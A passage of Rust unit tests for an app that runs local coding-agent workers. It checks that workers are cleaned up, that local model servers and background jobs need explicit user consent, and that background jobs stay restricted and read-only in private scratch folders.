        assert!(env("LOCAL_AGENT_WORKER_BIN").is_some() && env("LOCAL_AGENT_FENCE_DIR").is_some());
        assert_eq!(env("LOCAL_AGENT_ACP_DIR"), None, "no third-party adapters' folder");
    }

    #[tokio::test]
    async fn a_worker_that_never_got_going_is_swept_and_its_logins_returned_before_its_folder_goes() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        let mut launch = rig.launch.clone();
        launch.node = rig.base.join("no-such-node");
        let id = uuid::Uuid::new_v4().to_string();
        let args = StartArgs {
            job_id: Some(id.clone()),
            ..rig.args(Some("claude-code"))
        };
        let err = rig.svc.start_with(args, launch).await.unwrap_err();
        assert!(err.starts_with("could not start the launcher"), "{err}");
        assert_eq!(
            rig.fence_calls(),
            ["sweep All branches=0 folder=true", "logins folder=true"],
            "sweep, then logins, while its folder is still there"
        );
        assert!(!rig.base.join("data/local-agent/jobs").join(&id).exists(), "then the folder went");
        let fences = rig.base.join("data/local-agent/fence");
        assert!(!fences.join(&id).exists() && !fences.join(format!("{id}.open")).exists(), "and its markers");
    }

    /// A worker's edit job: writes the readme, says its pid, calls `finish`.
    const WORKER_CLEAN_EDIT: &str = r#"
while IFS= read -r line; do
  case "$line" in
    *'"type":"start"'*|*'"type":"resume"'*)
      printf '{"type":"session","sessionId":"%s","streamIndex":0}\n' "$LOCAL_AGENT_JOB_ID"
      printf '{"type":"event","event":{"kind":"text","delta":"pid=%s"}}\n' "$$"
      printf 'changed by the agent\n' > "$LOCAL_AGENT_FOLDER/README.md"
      printf '{"type":"event","event":{"kind":"finish","summary":"Update the readme"}}\n'
      printf '{"type":"event","event":{"kind":"status","status":"waiting"}}\n'
      ;;
    *'"type":"stop"'*)
      printf '{"type":"event","event":{"kind":"status","status":"cancelled"}}\n'
      exit 0
      ;;
  esac
done
"#;

    #[tokio::test]
    async fn a_workers_commit_waits_for_the_sweep_outside_its_adapters_tree() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        std::fs::write(rig.base.join("agent/workers/worker.sh"), WORKER_CLEAN_EDIT).unwrap();
        let repo = rig.base.join("home/repo");
        std::fs::create_dir_all(&repo).unwrap();
        let git = |args: &[&str]| {
            let out = std::process::Command::new("/usr/bin/git")
                .args(args)
                .current_dir(&repo)
                .env("GIT_CONFIG_GLOBAL", "/dev/null")
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .output()
                .unwrap();
            assert!(out.status.success(), "git {args:?}");
        };
        git(&["init", "-q", "-b", "main"]);
        std::fs::write(repo.join("README.md"), "original\n").unwrap();
        git(&["add", "-A"]);
        git(&["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "init"]);
        let grant = rig.svc.add_grant(repo.clone(), GrantMode::Edit).await.unwrap();
        let id = rig
            .svc
            .start_with(
                StartArgs {
                    grant_id: grant.id,
                    mode: Some("edit".into()),
                    ..rig.args(Some("claude-code"))
                },
                rig.launch.clone(),
            )
            .await
            .unwrap()
            .job_id;
        rig.rec
            .wait_for("the commit", |e| e.job_id == id && e.event["kind"] == "branch")
            .await;
        let pid = rig.given(&id, 0).await["pid"].clone();
        assert_eq!(
            rig.fence_calls(),
            [format!("sweep OutsideTree({pid}) branches=0 folder=true")],
            "before the commit, what left the adapter's tree; the adapter's own tree is spared"
        );
    }

    #[tokio::test]
    async fn a_worker_is_told_the_ports_of_our_listeners_running_when_it_launches() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        // Our own agent's job, its eve server on 4123 (its `ready` line).
        let eve = rig.start(None).await.unwrap();
        rig.waiting(&eve).await;
        let id = rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.given(&id, 0).await["closed"], "4123", "the running eve server's port; the worker's own 0 isn't one");
        // Once that job is gone, its port isn't closed to the next worker.
        rig.svc.stop(eve.clone()).await.unwrap();
        rig.exit_of(&eve).await;
        rig.waiting(&id).await;
        rig.svc.stop(id.clone()).await.unwrap();
        rig.exit_of(&id).await;
        rig.resume(&id).await.unwrap();
        assert_eq!(rig.given(&id, 1).await["closed"], "");
    }

    // ---- Models-and-jobs: local_models_request_change (S3) ----

    #[tokio::test]
    async fn a_local_model_change_asks_first_and_reaches_no_address_before_the_yes() {
        let rig = rig_with(None);
        // A public address: never looked up or asked before the confirm, so a
        // no says nothing about it, and the page learns nothing.
        rig.rec.answers.lock().unwrap().push_back(false);
        let out = rig.svc.local_model_request("http://192.0.2.1:11434".into(), Some("m".into())).await;
        assert_eq!(out.unwrap(), DECLINED);
        let asked = rig.rec.asked.lock().unwrap().clone();
        assert_eq!(asked.len(), 1);
        let p = &asked[0];
        assert_eq!((p.allow.as_str(), p.deny.as_str()), ("Use it", "Not now"), "Not now is the default button");
        assert!(p.warning);
        assert_eq!(p.title, "Use m on this computer?");
        assert!(p.body.contains("http://192.0.2.1:11434") && p.body.contains("maker could not be checked"));
        assert!(p.body.contains("mail, contacts and notes"));

        // A yes, then anything wrong with the server is one sentence, and nothing is kept.
        for addr in ["http://192.0.2.1:11434".to_string(), {
            let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
            let port = l.local_addr().unwrap().port();
            drop(l);
            format!("http://127.0.0.1:{port}")
        }] {
            rig.rec.answers.lock().unwrap().push_back(true);
            let err = rig.svc.local_model_request(addr.clone(), Some("m".into())).await.unwrap_err();
            assert_eq!(err, ADDED_NOT_USABLE, "{addr}");
        }
        assert!(rig.on_disk().added().is_empty(), "nothing saved");
        // A malformed address is refused for its shape, before any confirm.
        assert!(rig.svc.local_model_request("ftp://x".into(), None).await.is_err());
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 3);
    }

    #[tokio::test]
    async fn one_local_model_confirm_at_a_time_and_no_answer_is_a_no() {
        let rig = rig_with(None);
        rig.rec.hold.store(true, Ordering::SeqCst);
        let first = rig.svc.local_model_request("relay".into(), None);
        let second = async {
            while rig.rec.asked.lock().unwrap().is_empty() {
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            rig.svc.local_model_request("http://127.0.0.1:8080".into(), None).await
        };
        let (first, second) = tokio::join!(first, second);
        assert_eq!(second.unwrap_err(), ANOTHER_LOCAL_MODEL_ASK);
        assert_eq!(first.unwrap(), DECLINED, "unanswered within its wait: a no");
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1, "the second was refused without a confirm");
        // The first one's confirm is down: the next may ask.
        rig.rec.hold.store(false, Ordering::SeqCst);
        assert_eq!(rig.svc.local_model_request("relay".into(), None).await.unwrap(), CONFIRMED);
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
    }

    #[tokio::test]
    async fn a_fixed_server_not_found_is_refused_without_a_confirm() {
        let rig = rig_with(None);
        let err = rig.svc.local_model_request("ollama".into(), Some("qwen3:32b".into())).await.unwrap_err();
        assert!(err.contains("doesn't list qwen3:32b"), "{err}");
        assert!(rig.rec.asked.lock().unwrap().is_empty());
    }

    impl Rig {
        fn stored_allowed(&self) -> Vec<String> {
            let text = std::fs::read_to_string(self.base.join("data/local-agent").join(STORE_FILE)).unwrap_or_default();
            serde_json::from_str::<Stored>(&text).map(|s| s.allowed_servers).unwrap_or_default()
        }
    }

    #[tokio::test]
    async fn a_servers_yes_for_jobs_is_one_confirm_saying_what_is_sent_and_is_taken_back_without_one() {
        let rig = rig_with(None);
        // No answer: a no, nothing saved.
        rig.rec.hold.store(true, Ordering::SeqCst);
        assert_eq!(rig.svc.local_model_request("ollama".into(), None).await.unwrap(), DECLINED);
        assert!(rig.stored_allowed().is_empty());
        rig.rec.hold.store(false, Ordering::SeqCst);
        assert_eq!(rig.svc.local_model_request("ollama".into(), None).await.unwrap(), CONFIRMED);
        let asked = rig.rec.asked.lock().unwrap().clone();
        assert_eq!(asked.len(), 2);
        assert_eq!(asked[1].title, "Let Native Intelligence use the models in Ollama on this computer?");
        assert!(asked[1].body.contains("send their text to it"), "{}", asked[1].body);
        assert_eq!(rig.stored_allowed(), vec!["ollama".to_string()]);
        // Already allowed: no second confirm.
        assert_eq!(rig.svc.local_model_request("ollama".into(), None).await.unwrap(), CONFIRMED);
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
        // Taken back: no confirm, saved.
        assert_eq!(rig.svc.local_model_request("off:ollama".into(), None).await.unwrap(), CONFIRMED);
        assert!(rig.stored_allowed().is_empty());
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
        // Never a model with a take-back, never something that isn't a server.
        assert!(rig.svc.local_model_request("off:ollama".into(), Some("m".into())).await.is_err());
        assert!(rig.svc.local_model_request("off:nonsense".into(), None).await.is_err());
    }

    #[tokio::test]
    async fn an_added_server_on_your_network_never_gets_a_yes_for_jobs() {
        let rig = rig_with(Some(r#"{"servers":[{"url":"http://192.0.2.1:11434","kind":"ollama"}]}"#));
        // Not this computer (here not even private): refused before any confirm.
        assert!(rig.svc.local_model_request("http://192.0.2.1:11434".into(), None).await.is_err());
        assert!(rig.rec.asked.lock().unwrap().is_empty());
        assert!(rig.stored_allowed().is_empty());
    }

    #[tokio::test]
    async fn an_added_loopback_server_gets_its_own_yes_for_jobs() {
        let rig = rig_with(Some(r#"{"servers":[{"url":"http://127.0.0.1:9","kind":"ollama"}]}"#));
        assert_eq!(rig.svc.local_model_request("http://127.0.0.1:9".into(), None).await.unwrap(), CONFIRMED);
        let asked = rig.rec.asked.lock().unwrap().clone();
        assert!(asked[0].title.contains("Ollama (added by you)"), "{}", asked[0].title);
        assert_eq!(rig.stored_allowed(), vec!["http://127.0.0.1:9".to_string()]);
    }

    #[tokio::test]
    async fn the_chosen_models_server_is_not_a_yes_for_jobs_its_other_models_need_the_confirm() {
        // A 0.2.118-era person: a model chosen on an added loopback server, no allowedServers.
        let rig = rig_with(Some(
            r#"{"model":{"kind":"added","url":"http://127.0.0.1:9","model":"m"},"servers":[{"url":"http://127.0.0.1:9","kind":"ollama"}]}"#,
        ));
        let list = rig.svc.local_models_list(true).await.unwrap();
        let line = list.servers.iter().find(|s| s.id == "http://127.0.0.1:9").unwrap();
        assert!(line.on_this_computer && !line.allowed, "reported allowed by the choice alone");
        // Its yes for jobs is asked, not assumed.
        assert_eq!(rig.svc.local_model_request("http://127.0.0.1:9".into(), None).await.unwrap(), CONFIRMED);
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1, "the confirm was put up");
        assert_eq!(rig.stored_allowed(), vec!["http://127.0.0.1:9".to_string()]);
        let list = rig.svc.local_models_list(false).await.unwrap();
        assert!(list.servers.iter().find(|s| s.id == "http://127.0.0.1:9").unwrap().allowed);
        // Turn off takes it back for real; the chosen model stays chosen.
        rig.svc.allow_server("http://127.0.0.1:9".into(), false).await.unwrap();
        let list = rig.svc.local_models_list(false).await.unwrap();
        assert!(!list.servers.iter().find(|s| s.id == "http://127.0.0.1:9").unwrap().allowed, "Turn off didn't take");
        assert_eq!(list.chosen.and_then(|c| c.model).as_deref(), Some("m"));
    }

    #[tokio::test]
    async fn the_heartbeats_list_reuses_its_last_look_and_never_makes_the_model_menu_appear() {
        let rig = rig_with(None);
        let _ = rig.svc.local_models_list(false).await.unwrap();
        let first = rig.svc.servers_looked.lock().unwrap().as_ref().map(|l| l.at);
        if super::super::LOCAL_AGENT_RUNS_HERE {
            assert!(first.is_some(), "the look is kept");
        }
        let _ = rig.svc.local_models_list(false).await.unwrap();
        assert_eq!(rig.svc.servers_looked.lock().unwrap().as_ref().map(|l| l.at), first, "looked again within {LOOK_AGAIN_AFTER:?}");
        // The list never makes the tray's Model menu appear (nothing looked before it).
        let view = rig.svc.models().await.unwrap();
        assert_eq!(view.servers, None);
        assert!(!view.model_shown());
        // A change (a yes, a take-back) forgets the look: the next list looks again.
        rig.svc.allow_server("ollama".into(), false).await.unwrap();
        assert!(rig.svc.servers_looked.lock().unwrap().is_none());
        // An explicit ask looks again now.
        let _ = rig.svc.local_models_list(false).await.unwrap();
        let again = rig.svc.servers_looked.lock().unwrap().as_ref().map(|l| l.at);
        let _ = rig.svc.local_models_list(true).await.unwrap();
        if super::super::LOCAL_AGENT_RUNS_HERE {
            assert_ne!(rig.svc.servers_looked.lock().unwrap().as_ref().map(|l| l.at), again);
        }
    }

    #[tokio::test]
    async fn the_servers_list_says_which_are_on_this_computer() {
        let rig = rig_with(Some(
            r#"{"servers":[{"url":"http://127.0.0.1:9","kind":"ollama"},{"url":"http://192.0.2.1:11434","kind":"ollama"}]}"#,
        ));
        let list = rig.svc.local_models_list(true).await.unwrap();
        let here = |url: &str| list.servers.iter().find(|s| s.url == url).unwrap().on_this_computer;
        assert!(here("http://127.0.0.1:9"));
        assert!(!here("http://192.0.2.1:11434"), "not this computer (here not even private)");
        let json = serde_json::to_value(&list).unwrap();
        assert!(json["servers"][0].get("onThisComputer").is_some(), "{json}");
    }

    // ---- Models-and-jobs phase 5: background jobs ----

    fn background_args(worker: Option<&str>) -> StartArgs {
        StartArgs {
            grant_id: BACKGROUND_GRANT.into(),
            request: "dream about the week".into(),
            model_token: Some(TOKEN.into()),
            worker: worker.map(str::to_string),
            background: true,
            ..StartArgs::default()
        }
    }

    impl Rig {
        async fn start_background(&self, args: StartArgs) -> Result<String, String> {
            self.svc.start_with(args, self.launch.clone()).await.map(|r| r.job_id)
        }

        fn asked(&self) -> Vec<super::super::prompts::NativePrompt> {
            self.rec.asked.lock().unwrap().clone()
        }

        fn scratch(&self, job: &str) -> PathBuf {
            self.base.join("data/local-agent/background").join(job)
        }
    }

    #[tokio::test]
    async fn a_background_job_runs_only_on_the_background_yes_restricted_in_an_empty_private_folder() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        let status = rig.svc.status().await.unwrap();
        assert!(status.background_jobs, "this app takes background starts");
        assert!(status.background_agents.is_empty(), "no background yes yet");

        // No yes: refused, and never a confirm at run time.
        let refused = rig.start_background(background_args(Some("claude-code"))).await.unwrap_err();
        assert!(refused.starts_with(BACKGROUND_NOT_ALLOWED), "{refused}");
        assert!(rig.asked().is_empty(), "a background start never asks");
        assert!(rig.jobs_on_disk().jobs.is_empty());

        // The yes: one native confirm, its safe button the default.
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
        let asked = rig.asked();
        assert_eq!(asked.len(), 1);
        assert_eq!(asked[0].deny, super::super::prompts::BACKGROUND_DENY);
        assert!(asked[0].title.contains("Claude Code") && asked[0].body.contains("Dreamer"), "{:?}", asked[0]);
        assert!(asked[0].body.contains("subscription") && asked[0].body.contains("no shell, no files and no web"));
        // Asked once: a second yes is already there.
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
        assert_eq!(rig.asked().len(), 1, "never asked twice");
        assert_eq!(rig.on_disk().background_agents, vec!["claude-code".to_string()]);
        assert_eq!(rig.svc.status().await.unwrap().background_agents, vec!["claude-code".to_string()]);

        // Now it starts, with no confirm: read only, restricted, in a fresh
        // scratch folder of its own.
        let id = rig.start_background(background_args(Some("claude-code"))).await.unwrap();
        let got = rig.given(&id, 0).await;
        assert_eq!(rig.asked().len(), 1, "no confirm at run time");
        assert_eq!(got["script"], "worker.sh");
        assert_eq!(got["worker"], "claude-code");
        assert_eq!(got["restricted"], "1", "Native Intelligence's tools only");
        assert_eq!(got["mode"], "read");
        let scratch = rig.scratch(&id);
        assert_eq!(got["folder"], scratch.display().to_string(), "its own scratch folder, canonical");
        let meta = std::fs::symlink_metadata(&scratch).unwrap();
        assert!(meta.is_dir());
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(meta.permissions().mode() & 0o777, 0o700, "private");
        }
        assert_eq!(std::fs::read_dir(&scratch).unwrap().count(), 0, "empty");
        let job = rig.jobs_on_disk().job(&id).unwrap().clone();
        assert!(job.background);
        assert_eq!(job.grant_id, BACKGROUND_GRANT);
        assert_eq!(job.mode, GrantMode::Read);
        assert!(job.worktree.is_none() && job.branch.is_none(), "no worktree, no git");
        assert!(
            rig.rec.notices.lock().unwrap().iter().any(|(t, _)| t == "Claude Code started a background job for Native Intelligence"),
            "its own banner"
        );

        // Turning the yes off needs no confirm, stops the job and its folder goes.
        rig.waiting(&id).await;
        assert_eq!(rig.svc.background_request("claude-code".into(), false).await.unwrap(), CONFIRMED);
        assert_eq!(rig.asked().len(), 1, "taking it back asks nothing");
        rig.exit_of(&id).await;
        rig.svc.models().await.unwrap();
        assert!(!scratch.exists(), "the scratch folder goes with its run");
        assert!(rig.on_disk().background_agents.is_empty());
        assert!(rig.svc.status().await.unwrap().background_agents.is_empty());
        // A resume of it stays a background job, and is refused without the yes.
        let again = rig.resume(&id).await.unwrap_err();
        assert!(again.starts_with(BACKGROUND_NOT_ALLOWED), "{again}");
        let mut as_foreground = rig.args(Some("claude-code"));
        as_foreground.job_id = Some(id.clone());
        assert_eq!(
            rig.svc.start_with(as_foreground, rig.launch.clone()).await.unwrap_err(),
            "this job is a background job; it starts only as one"
        );
        let refused = rig.start_background(background_args(Some("claude-code"))).await.unwrap_err();
        assert!(refused.starts_with(BACKGROUND_NOT_ALLOWED), "{refused}");
        assert_eq!(rig.asked().len(), 1);
    }

    #[tokio::test]
    async fn on_a_local_model_a_background_job_runs_and_a_job_in_a_folder_is_still_refused() {
        let rig = rig().await;
        let both = || rig.found(vec![found(LocalServer::Ollama, true, &["llama3.1:8b"])], &["claude-code"]);
        both().await;
        rig.set_up("claude-code").await.unwrap();
        // One started on the relay keeps running through the switch; a job in a folder is parked.
        let before = rig.start_background(background_args(Some("claude-code"))).await.unwrap();
        let folder = rig.start(Some("claude-code")).await.unwrap();
        rig.waiting(&before).await;
        rig.waiting(&folder).await;
        rig.svc.set_model(local(LocalServer::Ollama, "llama3.1:8b")).await.unwrap();
        assert_eq!(rig.exit_of(&folder).await.event["reason"], PARKED);
        both().await;
        // Still offered, and its background yes still stands.
        let status = rig.svc.status().await.unwrap();
        assert_eq!(status.workers.iter().map(|w| w.id.as_str()).collect::<Vec<_>>(), ["claude-code"]);
        assert_eq!(status.background_agents, ["claude-code"]);
        // A background start runs, restricted, on the coding agent's own model: no local server is handed over.
        let id = rig.start_background(background_args(Some("claude-code"))).await.unwrap();
        let got = rig.given(&id, 0).await;
        assert_eq!((got["restricted"].as_str(), got["mode"].as_str()), ("1", "read"));
        assert_eq!(got["folder"], rig.scratch(&id).display().to_string());
        // A start in a folder would send the folder to its vendor: refused, as before.
        let refused = rig.start(Some("claude-code")).await.unwrap_err();
        assert!(refused.contains("this Mac uses a local model"), "{refused}");
        // And the one from before the switch was never stopped.
        rig.svc.stop(before.clone()).await.unwrap();
        assert_ne!(rig.exit_of(&before).await.event["reason"], PARKED);
    }

    #[tokio::test]
    async fn a_background_resume_runs_in_a_fresh_scratch_folder_again() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.set_up("claude-code").await.unwrap();
        let id = rig.start_background(background_args(Some("claude-code"))).await.unwrap();
        rig.given(&id, 0).await;
        rig.waiting(&id).await;
        std::fs::write(rig.scratch(&id).join("left-behind"), "x").unwrap();
        rig.svc.stop(id.clone()).await.unwrap();
        rig.exit_of(&id).await;
        assert!(!rig.scratch(&id).exists());
        rig.resume(&id).await.unwrap();
        let got = rig.given(&id, 1).await;
        assert_eq!((got["restricted"].as_str(), got["mode"].as_str()), ("1", "read"), "still a background job");
        assert_eq!(got["folder"], rig.scratch(&id).display().to_string());
        assert_eq!(std::fs::read_dir(rig.scratch(&id)).unwrap().count(), 0, "empty again");
        assert_eq!(rig.asked().len(), 1, "the yes's confirm only");
        // A foreground job keeps its folder and runs unrestricted.
        let fg = rig.start(Some("claude-code")).await.unwrap();
        let got = rig.given(&fg, 0).await;
        assert_eq!(got["restricted"], "none");
        assert_eq!(got["folder"], rig.base.join("home/project").display().to_string());
    }

    #[tokio::test]
    async fn a_background_start_is_refused_for_an_agent_not_marked_a_real_grant_a_branch_or_an_edit() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code", "codex"]).await;
        // This rig's registry leaves Codex unmarked (`backgroundJobs: false`, as bundles before 0.2.123 did).
        assert_eq!(
            rig.set_up("codex").await.unwrap_err(),
            "Codex can\u{2019}t run background jobs in this version of Native Intelligence."
        );
        assert!(rig.set_up("cursor").await.is_err(), "not in the registry");
        assert!(rig.svc.background_request("../x".into(), false).await.is_err(), "not an id");
        assert!(rig.asked().is_empty(), "none of these asked");

        rig.set_up("claude-code").await.unwrap();
        assert_eq!(rig.svc.status().await.unwrap().background_agents, vec!["claude-code".to_string()]);

        let codex = rig.start_background(background_args(Some("codex"))).await.unwrap_err();
        assert!(codex.starts_with(BACKGROUND_NOT_ALLOWED), "{codex}");
        let none = rig.start_background(background_args(None)).await.unwrap_err();
        assert!(none.starts_with(BACKGROUND_NOT_ALLOWED), "eve's launcher runs no background job: {none}");
        let real_grant = StartArgs { grant_id: rig.grant.clone(), ..background_args(Some("claude-code")) };
        assert!(rig.start_background(real_grant).await.unwrap_err().contains("\"background\""));
        let branch = StartArgs { base_branch: Some("main".into()), ..background_args(Some("claude-code")) };
        assert!(rig.start_background(branch).await.unwrap_err().contains("baseBranch is refused"));
        let edit = StartArgs { mode: Some("edit".into()), ..background_args(Some("claude-code")) };
        assert!(rig.start_background(edit).await.unwrap_err().contains("only reads"));
        // The literal grant id without `background` is no grant at all.
        let plain = StartArgs { background: false, ..background_args(Some("claude-code")) };
        assert!(rig.start_background(plain).await.is_err());
        assert!(rig.jobs_on_disk().jobs.is_empty(), "nothing started");
        // The model is checked as on any start.
        let model = StartArgs { model: Some("no-such-model".into()), ..background_args(Some("claude-code")) };
        assert!(rig.start_background(model).await.is_err());
        let ok = StartArgs { mode: Some("read".into()), ..background_args(Some("claude-code")) };
        assert!(rig.start_background(ok).await.is_ok(), "read is its mode");
        assert_eq!(rig.asked().len(), 1);
    }

    #[tokio::test]
    async fn a_no_or_no_answer_leaves_background_jobs_off() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.answers.lock().unwrap().push_back(false);
        assert_eq!(rig.set_up("claude-code").await.unwrap(), DECLINED);
        assert!(rig.on_disk().background_agents.is_empty());
        assert!(rig.svc.status().await.unwrap().background_agents.is_empty());
        // Off when already off: confirmed, nothing asked.
        assert_eq!(rig.svc.background_request("claude-code".into(), false).await.unwrap(), CONFIRMED);
        assert_eq!(rig.asked().len(), 1);
    }

    #[tokio::test]
    async fn removing_a_coding_agent_clears_its_background_yes() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.set_up("claude-code").await.unwrap();
        let id = rig.start_background(background_args(Some("claude-code"))).await.unwrap();
        rig.given(&id, 0).await;
        rig.remove("claude-code").await;
        rig.exit_of(&id).await;
        assert!(rig.on_disk().background_agents.is_empty(), "the yes goes with the agent");
        assert!(rig.svc.status().await.unwrap().background_agents.is_empty());
        let refused = rig.start_background(background_args(Some("claude-code"))).await.unwrap_err();
        assert!(refused.starts_with(BACKGROUND_NOT_ALLOWED), "{refused}");
        // Set up again: the whole setup, the confirm included.
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
        assert_eq!(rig.asked().len(), 2);
    }

    #[tokio::test]
    async fn setup_checks_installed_then_the_yes_then_signed_in_and_a_test_message_and_only_then_keeps_it() {
        use super::super::setup::Probe;
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
        assert_eq!(
            *rig.probes.lock().unwrap(),
            vec![(Probe::SignIn, "claude-code".to_string()), (Probe::Turn, "claude-code".to_string())],
            "after the yes: signed in, then the test message"
        );
        assert_eq!(rig.asked().len(), 1);
        assert_eq!(rig.asked()[0].title, "Let Claude Code run your background jobs?");
        assert!(rig.asked()[0].body.contains("one short test message"));
        assert_eq!(rig.on_disk().background_agents, ["claude-code"]);
        // Already set up: nothing checked or asked again.
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
        assert_eq!(rig.probes.lock().unwrap().len(), 2);
        assert_eq!(rig.asked().len(), 1);
    }

    #[tokio::test]
    async fn no_process_of_the_agent_starts_before_the_yes_and_a_no_holds_the_next_ask_back() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.answers.lock().unwrap().push_back(false);
        assert_eq!(rig.set_up("claude-code").await.unwrap(), DECLINED);
        assert!(rig.probes.lock().unwrap().is_empty(), "no check ran: the person said no");
        assert!(!rig.base.join("agent/checks.log").exists(), "nothing of the agent ran");
        assert!(rig.on_disk().background_agents.is_empty());
        // Asked again at once: refused, no confirm.
        let held = rig.set_up("claude-code").await.unwrap_err();
        assert!(held.starts_with("Claude Code wasn't set up for background jobs a few minutes ago"), "{held}");
        assert_eq!(rig.asked().len(), 1);
        // No answer is a no too, after the hold.
        past_the_backoff().await;
        rig.rec.hold.store(true, Ordering::SeqCst);
        assert_eq!(rig.set_up("claude-code").await.unwrap(), DECLINED);
        rig.rec.hold.store(false, Ordering::SeqCst);
        assert!(rig.set_up("claude-code").await.unwrap_err().contains("won't ask about it again"));
        assert!(rig.probes.lock().unwrap().is_empty());
        past_the_backoff().await;
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
    }

    #[tokio::test]
    async fn setup_refuses_an_agent_not_installed_not_signed_in_or_not_answering_and_keeps_no_yes() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        // Not signed in: after the yes, the adapter's sentence (the registry's hint).
        let hint = "Claude Code isn't signed in on this Mac. Open Terminal, run `claude`, then `/login`.";
        rig.probe_answers.lock().unwrap().0 = Err(hint.into());
        assert_eq!(rig.set_up("claude-code").await.unwrap_err(), hint);
        assert_eq!(rig.asked().len(), 1, "asked first");
        // The check itself got no answer.
        rig.probe_answers.lock().unwrap().0 = Err("it didn't answer within 30 seconds".into());
        assert_eq!(
            rig.set_up("claude-code").await.unwrap_err(),
            "Claude Code couldn't be checked, so it isn't set up for background jobs: it didn't answer within 30 seconds"
        );
        // Signed in, then the test message fails.
        rig.probe_answers.lock().unwrap().0 = Ok(());
        rig.probe_answers.lock().unwrap().1 = Err("Claude Code ended the turn (max_tokens).".into());
        assert_eq!(
            rig.set_up("claude-code").await.unwrap_err(),
            "Claude Code's test message failed, so it isn't set up for background jobs: Claude Code ended the turn \
             (max_tokens)."
        );
        assert_eq!(rig.asked().len(), 3);
        // Not installed: no CLI on the PATH. Nothing checked, nothing asked.
        rig.probe_answers.lock().unwrap().1 = Ok(());
        std::fs::remove_file(rig.base.join("bin/claude")).unwrap();
        rig.probes.lock().unwrap().clear();
        assert_eq!(
            rig.set_up("claude-code").await.unwrap_err(),
            "Claude Code isn't installed on this computer: there's no `claude` on your login shell's PATH. Native \
             Intelligence doesn't install it; install Claude Code yourself, sign in to it, then try again"
        );
        assert!(rig.probes.lock().unwrap().is_empty());
        assert_eq!(rig.asked().len(), 3);
        assert!(rig.on_disk().background_agents.is_empty(), "no yes kept by any of them");
        assert!(rig.svc.status().await.unwrap().background_agents.is_empty());
        // Each ended its setup: another may begin (it fails, as not installed).
        assert!(rig.set_up("claude-code").await.unwrap_err().contains("isn't installed"));
    }

    #[tokio::test]
    async fn a_setup_whose_yes_is_taken_back_meanwhile_keeps_nothing_and_one_runs_at_a_time() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.hold.store(true, Ordering::SeqCst);
        let meanwhile = async {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            while rig.rec.open.lock().unwrap().is_empty() {
                assert!(tokio::time::Instant::now() < deadline, "never asked");
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            assert_eq!(rig.set_up("claude-code").await.unwrap_err(), ANOTHER_SETUP, "one at a time");
            // Removed in Settings while its confirm is up, then "Allow".
            rig.remove("claude-code").await;
            let yes = rig.rec.open.lock().unwrap().pop().unwrap();
            let _ = yes.send(true);
        };
        let (set, ()) = tokio::join!(rig.set_up("claude-code"), meanwhile);
        assert_eq!(set.unwrap(), DECLINED, "taken back meanwhile: not kept");
        assert!(rig.on_disk().background_agents.is_empty());
        // Local Agents switched off: refused, and every yes goes.
        rig.rec.hold.store(false, Ordering::SeqCst);
        assert_eq!(rig.set_up("claude-code").await.unwrap(), CONFIRMED);
        let id = rig.start(Some("claude-code")).await.unwrap();
        rig.waiting(&id).await;
        assert_eq!(rig.on_disk().worker_folders.len(), 1);
        rig.svc.set_off(true).await.unwrap();
        let stored = rig.on_disk();
        assert!(stored.background_agents.is_empty() && stored.worker_folders.is_empty(), "every yes forgotten");
        assert_eq!(rig.set_up("claude-code").await.unwrap_err(), LOCAL_AGENTS_OFF);
    }

    /// The actor's side of the one-at-a-time mark: a late end of one setup
    /// never ends the next, and a stale setup's steps are refused.
    #[tokio::test]
    async fn a_late_end_of_one_setup_never_ends_the_next() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        let begin = || async {
            rig.svc
                .ask(|reply| super::super::Cmd::Workers(Cmd::SetupBegin { worker: "claude-code".into(), reply }))
                .await
                .unwrap()
        };
        let a = begin().await.unwrap().unwrap();
        // A's yes is kept: its mark stays until A ends.
        let since = a.since;
        let kept = rig
            .svc
            .ask(|reply| {
                super::super::Cmd::Workers(Cmd::BackgroundAnswer {
                    token: a.token,
                    worker: "claude-code".into(),
                    since,
                    reply,
                })
            })
            .await
            .unwrap()
            .unwrap();
        assert!(kept);
        rig.remove("claude-code").await;
        assert_eq!(begin().await.err().unwrap(), ANOTHER_SETUP, "still A's until it ends");
        let end = |token: u64| {
            let _ = rig.svc.cmds.send(super::super::Cmd::Workers(Cmd::SetupEnd {
                token,
                worker: "claude-code".into(),
                declined: false,
            }));
        };
        end(a.token);
        let b = begin().await.unwrap().unwrap();
        // A's end arrives again, late: B is still the one under way.
        end(a.token);
        assert_eq!(begin().await.err().unwrap(), ANOTHER_SETUP);
